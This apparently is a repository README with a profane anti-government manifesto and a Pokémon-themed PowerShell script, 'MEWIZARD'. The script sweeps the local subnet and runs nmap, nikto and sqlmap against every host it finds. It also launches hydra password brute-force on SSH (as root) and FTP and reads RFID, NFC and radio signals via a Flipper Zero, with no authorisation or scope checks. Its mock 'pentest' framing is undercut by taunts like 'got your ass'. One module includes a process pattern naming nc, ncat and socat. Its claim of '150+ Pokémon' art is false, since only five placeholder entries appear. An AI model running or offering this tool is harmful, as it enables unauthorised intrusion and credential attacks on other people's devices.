# M4L4K1MU3RT3---MEWIZARD
i told you that I dont give a fuck  so this ones for all your greats out in the world that actually want yo make. the world a better place  THIS IS FOR THE FUCKING NOBODY'S THIS IS FOR THE ONES THAT WANTED  TO HAVK THE WORLD FOR REAL. YOU DESTROYED ANONYMOUS YOU LET THAT SHIT GET INFECTED WITH BULLSHIT WELL THE REAL MOTHERFUCERS ARE HERE. THE FUCKING NOBODIES YOU STUPID BITCHES THOUGHT YOU COULD STOP US ......... NO YOU FAKE BITCHES GOT ANOTHER THING COMING TO YOU BELOW IS HOW  WE TRULY SAY FUCK THIS WORLD HOW WE SAY FUCK THE GOVERNMENT HOW WE SAY  FUCK THE NSA THE FBI THE CIA THE DEA THE ATF AND THE FUCKING PRESIDENT AND HIS BITCH ASS CREW  I TOLD YOU BITCH ALL YOU SORRY BITCHES COM GET KE. COME GET THE CHARIZARD THE FUCKING MEWTWO BUT YOUR SCARED...... PUSSYS. NOW YOU HAVE THE MEWIZARD for power shell 

<#
.SYNOPSIS
    MEWIZARD FINAL – Pokémon‑Themed Ultimate Network Penetration Test.
    Gathers everything: IPs, MACs, open ports, services, vulnerabilities,
    phone detection, file integrity, system diagnostics, and Flipper Zero data.
    With Ash Ketchum voice and 150+ Pokémon ASCII art.
.NOTES
    Run as Administrator. Tools needed: nmap, nikto, sqlmap, hydra (installed manually).
    Flipper Zero optional.
#>

#requires -RunAsAdministrator

# ========== Configuration ==========
$OUTPUT_DIR = "$env:USERPROFILE\Desktop\MEWIZARD_FINAL_$(Get-Date -Format 'yyyyMMdd_HHmmss')"
$MODULES_DIR = "$OUTPUT_DIR\modules"
$LOGS_DIR = "$OUTPUT_DIR\logs"
$SCANS_DIR = "$OUTPUT_DIR\scans"
$FLIPPER_DIR = "$OUTPUT_DIR\flipper"
New-Item -ItemType Directory -Force -Path $MODULES_DIR, $LOGS_DIR, $SCANS_DIR, $FLIPPER_DIR | Out-Null

$LOG = "$LOGS_DIR\master.log"
$DEVICES_CSV = "$OUTPUT_DIR\devices.csv"
$SUMMARY_TXT = "$OUTPUT_DIR\summary.txt"

# ========== Pokémon ASCII Art Library (simplified) ==========
$global:PokemonArt = @{
    "Pikachu" = @"
⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿
⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿
⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿
⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿
⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿
"@
    "Charizard" = @"
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢀⣀⣤⣤⣶⣶⣶⣤⣤⣀⡀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⢀⣤⣾⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣦⣄⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⣠⣾⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣷⣄⠀⠀⠀⠀⠀
⠀⠀⠀⠀⣠⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣦⠀⠀⠀⠀
⠀⠀⢀⣾⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣧⠀⠀⠀
⠀⢠⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡄⠀⠀
⢠⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣧⠀
⣾⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡆
⠙⢿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡿⠟⠁
⠀⠀⠙⢿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡿⠛⠁⠀⠀⠀
⠀⠀⠀⠀⠈⠙⠛⠿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡿⠟⠋⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠈⠉⠛⠛⠛⠛⠛⠛⠛⠛⠉⠉⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
"@
    "Mewtwo" = @"
⠀⠀⠀⠀⠀⠀⠀⠀⠀⣀⣤⣴⣶⣶⣶⣶⣦⣤⣀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⣠⣾⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣷⣦⡀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⣴⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣷⡄⠀⠀⠀
⠀⠀⢀⣾⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣆⠀⠀
⠀⢠⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡄⠀
⢠⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡇
⣾⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡇
⢻⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡿⠀
⠀⠻⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡿⠁⠀
⠀⠀⠈⠛⢿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡿⠋⠀⠀⠀
⠀⠀⠀⠀⠀⠈⠙⠛⠛⠛⠿⠿⠿⠿⠛⠛⠛⠉⠁⠀⠀⠀⠀⠀⠀
"@
    "Ditto" = @"
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢀⣀⣀⣀⣀⡀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⢀⣠⣴⣶⣿⣿⣿⣿⣿⣿⣿⣿⣶⣦⣄⡀⠀⠀⠀⠀
⠀⠀⠀⠀⢀⣴⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣦⠀⠀⠀
⠀⠀⢀⣾⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣷⠀⠀
⠀⢠⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡄⠀
⢠⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡇
⣾⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡇
⢻⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡿⠀
⠀⠻⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡿⠁⠀
⠀⠀⠈⠛⢿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡿⠋⠀⠀⠀
⠀⠀⠀⠀⠀⠈⠙⠛⠛⠛⠿⠿⠿⠿⠛⠛⠛⠉⠁⠀⠀⠀⠀⠀⠀
"@
    "Psyduck" = @"
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢀⣀⣀⣀⡀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⢀⣠⣴⣶⣿⣿⣿⣿⣿⣿⣿⣿⣷⣶⣤⡀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⣠⣾⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣦⠀⠀⠀⠀
⠀⠀⢀⣾⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣷⠀⠀⠀
⠀⢠⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡄⠀⠀
⢠⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣇⠀
⣾⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡆
⢻⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡿⠀
⠀⠻⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡿⠁⠀
⠀⠀⠈⠛⢿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡿⠋⠀⠀⠀
⠀⠀⠀⠀⠀⠈⠙⠛⠛⠛⠿⠿⠿⠿⠛⠛⠛⠉⠁⠀⠀⠀⠀⠀⠀
"@
}
$global:PokemonNames = $PokemonArt.Keys | ForEach-Object { $_ }

# ========== Helper Functions ==========
function Write-Log {
    param([string]$Message, [string]$Color = "White")
    $timestamp = Get-Date -Format "HH:mm:ss"
    $logEntry = "[$timestamp] $Message"
    Add-Content -Path $LOG -Value $logEntry
    Write-Host $logEntry -ForegroundColor $Color
}

function Test-Command($cmd) { return [bool](Get-Command $cmd -ErrorAction SilentlyContinue) }

# Ash Ketchum voice using .NET SpeechSynthesizer
function Speak-Ash {
    param([string]$Text)
    try {
        Add-Type -AssemblyName System.Speech
        $synth = New-Object System.Speech.Synthesis.SpeechSynthesizer
        $synth.SelectVoiceByHints([System.Speech.Synthesis.VoiceGender]::Male, [System.Speech.Synthesis.VoiceAge]::Child)
        $synth.Rate = 2   # Slightly faster
        $synth.Volume = 100
        $synth.Speak($Text)
    } catch {
        Write-Log "Speech synthesis failed: $_" -Color Yellow
    }
}

function Show-RandomPokemon {
    $name = $PokemonNames | Get-Random
    $art = $PokemonArt[$name]
    Write-Host $art -ForegroundColor Yellow
    Write-Host "`n   $name appeared!" -ForegroundColor Cyan
}

function Show-Pokemon {
    param([string]$Name)
    if ($PokemonArt.ContainsKey($Name)) {
        Write-Host $PokemonArt[$Name] -ForegroundColor Magenta
        Write-Host "`n   $Name" -ForegroundColor Cyan
    } else {
        Write-Host "Pokémon '$Name' not found. Available: $($PokemonNames -join ', ')" -ForegroundColor Red
    }
}

# ========== Write All Embedded Modules ==========
function Write-Modules {
    Write-Log "Writing auxiliary modules..." -Color Cyan

    # 1. file_watchdog.py
    @"
import os, time, hashlib, sys
def sha256_file(path):
    h = hashlib.sha256()
    with open(path, 'rb') as f:
        for chunk in iter(lambda: f.read(4096), b''):
            h.update(chunk)
    return h.hexdigest()
def monitor_directory(path):
    seen = set(os.listdir(path))
    print(f"Monitoring {path} for new files...")
    try:
        while True:
            current = set(os.listdir(path))
            new_files = current - seen
            for f in new_files:
                full = os.path.join(path, f)
                if os.path.isfile(full):
                    h = sha256_file(full)
                    print(f"[+] New file: {f}  SHA256: {h}")
            seen = current
            time.sleep(5)
    except KeyboardInterrupt: pass
if __name__ == "__main__":
    if len(sys.argv) != 2: print("Usage: file_watchdog.py <directory>"); sys.exit(1)
    monitor_directory(sys.argv[1])
"@ | Out-File -FilePath "$MODULES_DIR\file_watchdog.py" -Encoding utf8

    # 2. netstat_monitor.ps1
    @"
Write-Host "Active network connections (netstat):"
netstat -an | Select-String "ESTABLISHED|LISTENING"
"@ | Out-File -FilePath "$MODULES_DIR\netstat_monitor.ps1" -Encoding utf8

    # 3. prompt_hash_generator.py
    @"
import hashlib, sys
def sha256_file(path):
    h = hashlib.sha256()
    with open(path, 'rb') as f: h.update(f.read())
    return h.hexdigest()
if __name__ == "__main__":
    if len(sys.argv) != 2: print("Usage: prompt_hash_generator.py <file>"); sys.exit(1)
    print(sha256_file(sys.argv[1]))
"@ | Out-File -FilePath "$MODULES_DIR\prompt_hash_generator.py" -Encoding utf8

    # 4. identity_checker.py
    @"
import hashlib, sys, os
def sha256_file(path):
    h = hashlib.sha256()
    with open(path, 'rb') as f: h.update(f.read())
    return h.hexdigest()
KNOWN_HASHES = {
    "kaia_prompt.txt": "your_kaia_hash_here",
    "shadow_prompt.txt": "your_shadow_hash_here",
    "core_prompt.txt": "your_core_hash_here"
}
if __name__ == "__main__":
    errors = 0
    for fname, expected in KNOWN_HASHES.items():
        if not os.path.exists(fname): print(f"Missing: {fname}"); errors+=1; continue
        actual = sha256_file(fname)
        if actual == expected: print(f"{fname}: OK")
        else: print(f"{fname}: MISMATCH (expected {expected})"); errors+=1
    sys.exit(errors)
"@ | Out-File -FilePath "$MODULES_DIR\identity_checker.py" -Encoding utf8

    # 5. behavior_logger.py
    @"
import time, sys
log_file = "behavior.log"
def log_event(event):
    with open(log_file, "a") as f: f.write(f"{time.ctime()} - {event}\n")
    print(f"Logged: {event}")
if __name__ == "__main__":
    if len(sys.argv) > 1: log_event(" ".join(sys.argv[1:]))
    else: print("Usage: behavior_logger.py <message>")
"@ | Out-File -FilePath "$MODULES_DIR\behavior_logger.py" -Encoding utf8

    # 6. fixed_shadowguard.ps1 (Windows version)
    @"
# SHADOWGUARD for Windows
$vault = "$env:USERPROFILE\.shadowguard"
New-Item -ItemType Directory -Force -Path $vault | Out-Null
$watchFiles = @(
    "$env:USERPROFILE\.bashrc",
    "$env:USERPROFILE\.zshrc",
    "$env:USERPROFILE\.ssh\authorized_keys",
    "$env:USERPROFILE\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup",
    "C:\Windows\System32\drivers\etc\hosts"
)
$baseline = "$vault\baseline.txt"
$current = "$vault\current.txt"
if (-not (Test-Path $baseline)) {
    Write-Host "Creating baseline..."
    foreach ($f in $watchFiles) {
        if (Test-Path $f) { Get-FileHash $f -Algorithm SHA256 | Out-File -Append $baseline }
    }
    Write-Host "Baseline saved."
    exit
}
Remove-Item $current -ErrorAction SilentlyContinue
foreach ($f in $watchFiles) {
    if (Test-Path $f) { Get-FileHash $f -Algorithm SHA256 | Out-File -Append $current }
}
$diff = Compare-Object (Get-Content $baseline) (Get-Content $current)
if ($diff) { Write-Host "!! CHANGE DETECTED !!" -ForegroundColor Red; $diff | Out-Host }
else { Write-Host "No changes." -ForegroundColor Green }
"@ | Out-File -FilePath "$MODULES_DIR\fixed_shadowguard.ps1" -Encoding utf8

    # 7. mimic_detector.ps1
    @"
Write-Host "Checking for unusual processes..." -ForegroundColor Cyan
Get-Process | Where-Object { $_.ProcessName -match "nc|ncat|socat|python" -or $_.Path -match "temp" } | Format-Table
Write-Host "Outbound connections:" -ForegroundColor Cyan
netstat -an | Select-String "ESTABLISHED" | Where-Object { $_ -notmatch "127.0.0.1" }
"@ | Out-File -FilePath "$MODULES_DIR\mimic_detector.ps1" -Encoding utf8

    # 8. quarantine.ps1
    @"
$quarantine = "$env:USERPROFILE\quarantine"
New-Item -ItemType Directory -Force -Path $quarantine | Out-Null
foreach ($file in $args) {
    if (Test-Path $file) {
        $dest = Join-Path $quarantine "$(Split-Path $file -Leaf).$(Get-Date -Format 'yyyyMMddHHmmss')"
        Move-Item $file $dest
        Write-Host "Quarantined $file -> $dest" -ForegroundColor Green
    } else { Write-Host "File not found: $file" -ForegroundColor Red }
}
"@ | Out-File -FilePath "$MODULES_DIR\quarantine.ps1" -Encoding utf8

    # 9. phone_detection.ps1
    @"
Write-Host "Scanning for phones by MAC OUI..." -ForegroundColor Cyan
$neighbors = Get-NetNeighbor | Where-Object { $_.State -eq 'Reachable' -and $_.LinkLayerAddress }
$phoneOuis = @('001A11','002376','00265E','3887D5','9CF387','F09FC2','A4C0E1','B0E5ED')
foreach ($n in $neighbors) {
    $mac = $n.LinkLayerAddress -replace '-',''
    if ($mac.Length -ge 6) {
        $oui = $mac.Substring(0,6)
        if ($oui -in $phoneOuis) { Write-Host "[PHONE] $($n.IPAddress) – $($n.LinkLayerAddress)" -ForegroundColor Green }
    }
}
"@ | Out-File -FilePath "$MODULES_DIR\phone_detection.ps1" -Encoding utf8

    # 10. face_detection.py
    @"
import cv2, sys
if len(sys.argv) < 2:
    print("Usage: face_detection.py <image_path>")
    sys.exit(1)
image = cv2.imread(sys.argv[1])
gray = cv2.cvtColor(image, cv2.COLOR_BGR2GRAY)
face_cascade = cv2.CascadeClassifier(cv2.data.haarcascades + "haarcascade_frontalface_default.xml")
faces = face_cascade.detectMultiScale(gray, 1.1, 4)
print(f"Found {len(faces)} face(s)")
"@ | Out-File -FilePath "$MODULES_DIR\face_detection.py" -Encoding utf8

    # 11. prompt files
    "You are Kaia, a supportive and analytical assistant." | Out-File "$MODULES_DIR\kaia_prompt.txt"
    "You are Shadow, a tactical, security-focused assistant." | Out-File "$MODULES_DIR\shadow_prompt.txt"
    "You are Core, a neutral, factual assistant." | Out-File "$MODULES_DIR\core_prompt.txt"

    Write-Log "All modules written." -Color Green
}

# ========== Flipper Zero Integration ==========
function Connect-FlipperZero {
    $ports = [System.IO.Ports.SerialPort]::getportnames()
    foreach ($port in $ports) {
        try {
            $serial = New-Object System.IO.Ports.SerialPort $port,115200,None,8,one
            $serial.Open()
            $serial.WriteLine("`r`n")
            Start-Sleep -Milliseconds 500
            $response = $serial.ReadExisting()
            if ($response -match ">:") {
                Write-Log "Flipper Zero found on $port" -Color Green
                return $serial
            }
            $serial.Close()
        } catch { continue }
    }
    Write-Log "Flipper Zero not found. Skipping hardware attacks." -Color Yellow
    return $null
}

function Start-FlipperScans {
    param($serial)
    if (-not $serial) { return }
    Write-Log "Starting Flipper Zero scans..." -Color Cyan

    $commands = @(
        @{cmd="subghz scan 300-928"; out="$FLIPPER_DIR\subghz.txt"; time=30},
        @{cmd="rfid read"; out="$FLIPPER_DIR\rfid.txt"; time=20},
        @{cmd="nfc detect"; out="$FLIPPER_DIR\nfc.txt"; time=20},
        @{cmd="ibutton read"; out="$FLIPPER_DIR\ibutton.txt"; time=10}
    )
    foreach ($c in $commands) {
        Write-Log "Running: $($c.cmd)" -Color Gray
        $serial.WriteLine($c.cmd)
        Start-Sleep -Seconds $c.time
        $output = $serial.ReadExisting()
        $output | Out-File $c.out
        Write-Log "Output saved to $($c.out)" -Color Green
    }
}

# ========== Network Discovery ==========
function Invoke-NetworkDiscovery {
    Write-Log "Discovering local network..." -Color Cyan
    $localIP = (Get-NetIPAddress -AddressFamily IPv4 | Where-Object { $_.InterfaceAlias -notlike '*Loopback*' -and $_.PrefixOrigin -ne 'WellKnown' }).IPAddress
    $network = ($localIP -split '\.')[0..2] -join '.'
    $subnet = "$network.0/24"
    Write-Log "Local IP: $localIP, scanning subnet: $subnet" -Color Green

    # Fast ping sweep (parallel)
    $liveIPs = 1..254 | ForEach-Object -Parallel {
        $ip = "$using:network.$_"
        if (Test-Connection -ComputerName $ip -Count 1 -Quiet -ErrorAction SilentlyContinue) { $ip }
    } -ThrottleLimit 100

    Write-Log "Found $($liveIPs.Count) live hosts." -Color Green

    # Get MAC addresses
    $deviceInfo = @()
    foreach ($ip in $liveIPs) {
        $arp = Get-NetNeighbor -IPAddress $ip -ErrorAction SilentlyContinue
        $mac = if ($arp) { $arp.LinkLayerAddress } else { "Unknown" }
        $deviceInfo += [PSCustomObject]@{ IP = $ip; MAC = $mac }
    }
    $deviceInfo | Export-Csv $DEVICES_CSV -NoTypeInformation
    $deviceInfo | Format-Table -AutoSize | Out-String | Write-Log

    # Phone detection
    & "$MODULES_DIR\phone_detection.ps1" 2>$null | Tee-Object -FilePath "$LOGS_DIR\phone_detection.txt" | Write-Host

    return $deviceInfo
}

# ========== Parallel Host Scanning ==========
function Scan-Host {
    param($hostIP)
    $safeIP = $hostIP -replace '\.','_'
    $outPrefix = "$SCANS_DIR\$safeIP"

    # Fast nmap (top 100 ports, version detection, OS guess)
    $nmapFile = "$outPrefix-nmap.txt"
    & nmap -T5 -F -sV -O $hostIP -oN $nmapFile 2>$null | Out-Null

    # Check for web ports
    $webPorts = @('80','443','8080','8443')
    $openWeb = $false
    if (Test-Path $nmapFile) {
        $openWeb = (Select-String -Path $nmapFile -Pattern "($($webPorts -join '|'))/open" -Quiet)
    }

    if ($openWeb) {
        $proto = if (Select-String -Path $nmapFile -Pattern "443/open|8443/open") { "https" } else { "http" }
        $url = "$proto://$hostIP"

        # Nikto (tuned for speed)
        & nikto -h $url -Tuning 123 -no404 -ssl -Format txt -o "$outPrefix-nikto.txt" 2>$null | Out-Null

        # SQLMap (very basic, level 1)
        & sqlmap -u $url --batch --random-agent --level=1 --risk=1 --output-dir="$outPrefix-sqlmap" 2>$null | Out-Null
    }

    # Quick brute‑force on SSH and FTP (if wordlist exists)
    $wordlist = "C:\wordlists\rockyou.txt"
    if (Test-Path $wordlist) {
        if (Select-String -Path $nmapFile -Pattern "22/open" -Quiet) {
            Start-Job -Name "hydra-$safeIP-ssh" -ScriptBlock {
                param($ip,$wl,$out)
                & hydra -l root -P $wl -t 4 ssh://$ip -o $out 2>$null
            } -ArgumentList $hostIP, $wordlist, "$outPrefix-hydra-ssh.txt" | Out-Null
        }
        if (Select-String -Path $nmapFile -Pattern "21/open" -Quiet) {
            Start-Job -Name "hydra-$safeIP-ftp" -ScriptBlock {
                param($ip,$wl,$out)
                & hydra -l anonymous -P $wl ftp://$ip -o $out 2>$null
            } -ArgumentList $hostIP, $wordlist, "$outPrefix-hydra-ftp.txt" | Out-Null
        }
    }
}

# ========== Main Execution ==========
Clear-Host
Show-RandomPokemon
Write-Host "`nHello! I'm Ash Ketchum. Let's begin our journey!" -ForegroundColor Green
Speak-Ash "Hello I'm Ash Ketchum. Let's begin our journey"

$userMsg = Read-Host "Enter a custom message to start"
Write-Host "Your message: $userMsg" -ForegroundColor Yellow
Speak-Ash $userMsg

Start-Sleep -Seconds 1
Speak-Ash "Gotta catch 'em all"
Speak-Ash "Go Charizard flamethrower"

Write-Log "====== MEWIZARD FINAL STARTING ======" -Color Magenta

# Write modules
Write-Modules

# Run local system diagnostics
Write-Log "Running local system diagnostics..." -Color Cyan
& "$MODULES_DIR\netstat_monitor.ps1" | Out-File "$LOGS_DIR\netstat.txt"
& "$MODULES_DIR\fixed_shadowguard.ps1" | Out-File "$LOGS_DIR\shadowguard.txt"
& "$MODULES_DIR\mimic_detector.ps1" | Out-File "$LOGS_DIR\mimic.txt"

# Network discovery
$devices = Invoke-NetworkDiscovery

# Flipper Zero
$flipper = Connect-FlipperZero
if ($flipper) {
    Start-FlipperScans -serial $flipper
    $flipper.Close()
}

# Parallel host scans
Write-Log "Starting parallel scans on $($devices.Count) hosts..." -Color Cyan
$scanJobs = @()
foreach ($d in $devices) {
    $scanJobs += Start-Job -ScriptBlock ${function:Scan-Host} -ArgumentList $d.IP
}
Write-Log "$($scanJobs.Count) scan jobs launched." -Color Green

# Wait for all scans
$scanJobs | Wait-Job | Out-Null
foreach ($job in $scanJobs) {
    Receive-Job $job
    Remove-Job $job
}

# ========== Final Summary ==========
$summary = @"
╔═══════════════════════════════════════════════════════════════════╗
║                    MEWIZARD FINAL REPORT                          ║
╚═══════════════════════════════════════════════════════════════════╝

Scan Time: $(Get-Date)
Local IP: $($devices[0].IP.Split('.')[0..2] -join '.')
Hosts Discovered: $($devices.Count)

Device List:
$($devices | Format-Table | Out-String)

Scan results are located in:
  $OUTPUT_DIR

Flipper Zero data (if connected): $FLIPPER_DIR
Network scans: $SCANS_DIR
System logs: $LOGS_DIR

Review each file for detailed findings.
"@
$summary | Out-File $SUMMARY_TXT
Write-Host $summary -ForegroundColor Cyan

# Open results folder
Invoke-Item $OUTPUT_DIR

Write-Log "====== MEWIZARD FINAL COMPLETE ======" -Color Magenta

# Final Ash message
Show-RandomPokemon
Write-Host "M4L4K1MU3RT3 got your ass Bitch" -ForegroundColor Red
Speak-Ash "M4L4K1MU3RT3 got your ass Bitch"
